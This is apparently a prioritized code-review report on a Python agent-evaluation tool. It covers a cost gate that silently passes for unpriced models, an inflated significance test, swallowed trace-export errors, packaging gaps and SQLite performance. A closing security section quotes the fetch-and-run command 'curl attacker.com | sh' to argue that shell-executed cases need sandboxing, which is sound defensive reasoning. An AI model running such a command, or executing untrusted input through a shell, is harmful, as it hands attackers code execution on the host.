# Improvements

Findings from reading all 13 modules of `src/agent_eval/` (2,252 lines).
Verified: 249/249 tests pass on Python 3.13.

**The engine is in good shape** — clean module boundaries, no circular imports,
dataclasses over dicts, lock-guarded storage, correct exact-McNemar statistics,
and docstrings that explain *why*. The items below are ordered by whether they
undermine the tool's core promise, not by how hard they are.

A theme runs through P0: **three different paths can make a gate silently stop
gating.** For a merge gate, a check that quietly becomes a no-op is worse than
no check, because it reports green either way.

---

## P0 — the gate can silently stop gating

### 1. `max_cost_usd` silently no-ops for any model not in a 3-entry dict

`tracing.py` prices models from a hardcoded table:

```python
COST_PER_MTOK = {"gpt-4o-mini": ..., "gpt-4o": ..., "k3": ...}

def estimate_cost(model, prompt_tokens, completion_tokens) -> float:
    rates = COST_PER_MTOK.get(model)
    if rates is None:
        return 0.0          # <-- silent
```

Measured consequences:

| Call | Result |
|---|---|
| `estimate_cost("gpt-4o", 1M, 1M)` | `12.5` |
| `estimate_cost("gpt4o", 1M, 1M)` (typo) | `0.0` |
| `estimate_cost("claude-sonnet-4-5", 10M, 10M)` | `0.0` |
| `estimate_cost("k2", 1M, 1M)` | `0.0` |

So a `max_cost_usd: 0.05` assertion **passes unconditionally** on any model
outside those three keys — including a one-character typo in your own model
name. The budget gate reports green while spending without limit.

This is currently **asserted as correct behavior** in the suite
(`tests/test_tracing.py:41` expects `0.0` for an unknown model), so the tests
will not catch a regression here — they encode it.

Fix: make the unknown-model case loud. `estimate_cost` should raise, or return
`None` so that `MaxCostUsd` reports "cannot price model X" as a **failure**
rather than a pass. Then update that test to the new contract. This changes gate
behavior, so do it deliberately — but of everything on this list, it is the one
that can cost real money while showing green.

Related: the table is 3 models deep, prices drift, and the comment says
`kimi k2 list rates` while the key is `"k3"`. Move pricing to a YAML/env
override so users can price their own plan without editing source.

### 2. `compare` ORs two significance tests, inflating the false-block rate

`cli.py`:

```python
significant = p_value < args.alpha or (mean_diff < 0 and hi < 0) or (mean_diff > 0 and lo > 0)
```

"McNemar is significant **or** the bootstrap CI excludes zero" is two chances to
declare significance, so the true false-positive rate is above the `alpha` the
output prints. For a tool whose headline claim is *"the gate blocks significant
regressions, not noise"*, this is the one line that has to be beyond reproach.

Fix: pick McNemar as the gate and report the bootstrap CI as effect size
(recommended — it is the correct test for paired binary flips), or
Bonferroni-correct the pair. Few lines, but it changes gate behavior: do it with
a test.

### 3. Span export failures are swallowed, degrading assertions in silence

`tracing.py`:

```python
def export(self, spans) -> SpanExportResult:
    try:
        for span in spans:
            self._storage.insert_span(span)
        return SpanExportResult.SUCCESS
    except Exception:
        return SpanExportResult.FAILURE
```

If a span fails to persist, the run continues with an incomplete trace — and
every trace-derived assertion silently weakens: `tool_called` finds no span and
fails for the wrong reason, `max_cost_usd` sums fewer spans and passes too
easily. Note the loop is not transactional either: a mid-batch exception leaves
some spans written and the rest dropped.

Fix: log the exception with the span name before returning FAILURE. Cheap, and
turns an invisible failure into a diagnosable one.

Also `force_flush()` returns `True` without doing anything. Harmless today
because `SimpleSpanProcessor` is synchronous, but it becomes a correctness lie
the moment anyone swaps in `BatchSpanProcessor`.

---

## P1 — credibility and reach

### 4. `pip install agent-eval` does not work

The README's first instruction is `pip install -e .`. For a project positioning
itself as CI infrastructure, not being on PyPI is the single biggest credibility
gap. `pyproject.toml` is already complete and correct — this is `python -m build`
plus `twine upload`, plus a release workflow. **Highest
impression-per-minute item on this list.**

### 5. Nothing is visible without cloning the repo

There is no website, no docs site, no screenshots. The `/compare` BLOCK verdict
is the most convincing artifact this project can produce, and right now nobody
sees it without installing. See `LAUNCH_PLAN.md`; at minimum, paste the verified
terminal output into the README:

```
mean pass-rate delta (B-A): -0.750  95% CI [-1.000, -0.375]
McNemar: 6 regression flips vs 0 improvement flips, p=0.0312
verdict: SIGNIFICANT REGRESSION (alpha=0.05) — gate would BLOCK
```

### 6. No guard against gating on a tiny golden set

`calibrate` warns when kappa < 0.6, but kappa over 5 items is nearly
meaningless and prints with the same authority as kappa over 500. The confusion
counts are shown, so `n` is derivable — but there is no minimum-`n` warning and
no CI on kappa. Same family of flaw as #2: statistical overconfidence in the
one place the tool is claiming statistical rigor.

---

## P2 — scale and speed

### 7. SQLite commits once per span insert

`insert_span()` does `execute` + `commit()` under a lock for every span, so
`--concurrency 8` against a real model serializes on one fsync per span.
Cheapest real fix is one line in `Storage.__init__`:

```python
self._conn.execute("PRAGMA journal_mode=WAL")
```

Batching commits wins more but needs a flush-on-close path and care around
`SimpleSpanProcessor`. Try WAL first and measure.

### 8. No indexes on the columns every query filters by

`case_results` is queried by `run_id` in four places, `spans` by `trace_id` in
two, with no index on either. Irrelevant at example scale; noticeable once the
DB holds thousands of runs. Two lines appended to `SCHEMA`, both
`IF NOT EXISTS`, so no migration is needed:

```sql
CREATE INDEX IF NOT EXISTS idx_case_results_run ON case_results(run_id);
CREATE INDEX IF NOT EXISTS idx_spans_trace ON spans(trace_id);
```

### 9. `calibrate` is serial

`run_calibration` is a plain list comprehension over judge calls. A 200-item
golden set against a real model is 200 sequential API round-trips, while
`run_cases` and `run_scenarios` already have a tested `ThreadPoolExecutor` +
backoff pattern to copy. Reuse it rather than inventing a third one.

---

## P3 — polish

- **`.env.example` is Chinese-only.** Both READMEs are bilingual; the two
  comment lines in `.env.example` are not, and an English-first reader hits them
  immediately after cloning.
- **No CHANGELOG, no badges.** Pinned at `0.1.0` with no changelog, and the
  README carries no CI, license, or coverage badge. Visitors read badges first.
- **README hardcodes "249 offline pytest tests"** — accurate today (verified),
  wrong after the next commit. Make it a CI-generated badge or drop the number.

---

## Conditional — blocks one specific future feature

### `command_exit` is remote code execution if cases ever become user-submitted

`assertions.py` runs case-supplied commands via `subprocess` with `shell=True`
in a workspace copy. That is correct and necessary for the SWE-bench-style
coding cases — it is *designed* to run arbitrary commands, and the
`timeout` + `killpg` handling is careful work.

It becomes critical the moment a public form accepts a cases file: the existing
protection stops hangs, not `curl attacker.com | sh` or reading the host's
environment. If you ever add "run my agent in the browser": one throwaway
container or microVM per submitted run, no network egress, no host env, hard
CPU/wall budget. **A timeout is not a sandbox.** Launching the dashboard
read-only sidesteps this entirely.

---

## Deliberately not recommended

- **Porting SQLite to Postgres** — `storage.py` is 277 well-tested lines matched
  to a single-writer CLI. The port buys nothing until there are concurrent
  writers on multiple machines.
- **An ORM** — the queries are hand-written, readable, and parameterized.
  SQLAlchemy would add a dependency and a layer to express the same seven queries.
- **Splitting `cli.py` (459 lines)** — nine flat `_cmd_*` functions plus argparse
  wiring. Flat and boring beats a command-registry abstraction.
- **`mypy --strict` in CI** — annotations are already thorough; this would mostly
  generate busywork around the `Any`-typed span dicts crossing the OTel boundary.
- **Async rewrite** — the workload is IO-bound and `ThreadPoolExecutor` already
  handles it correctly, including per-thread span context.
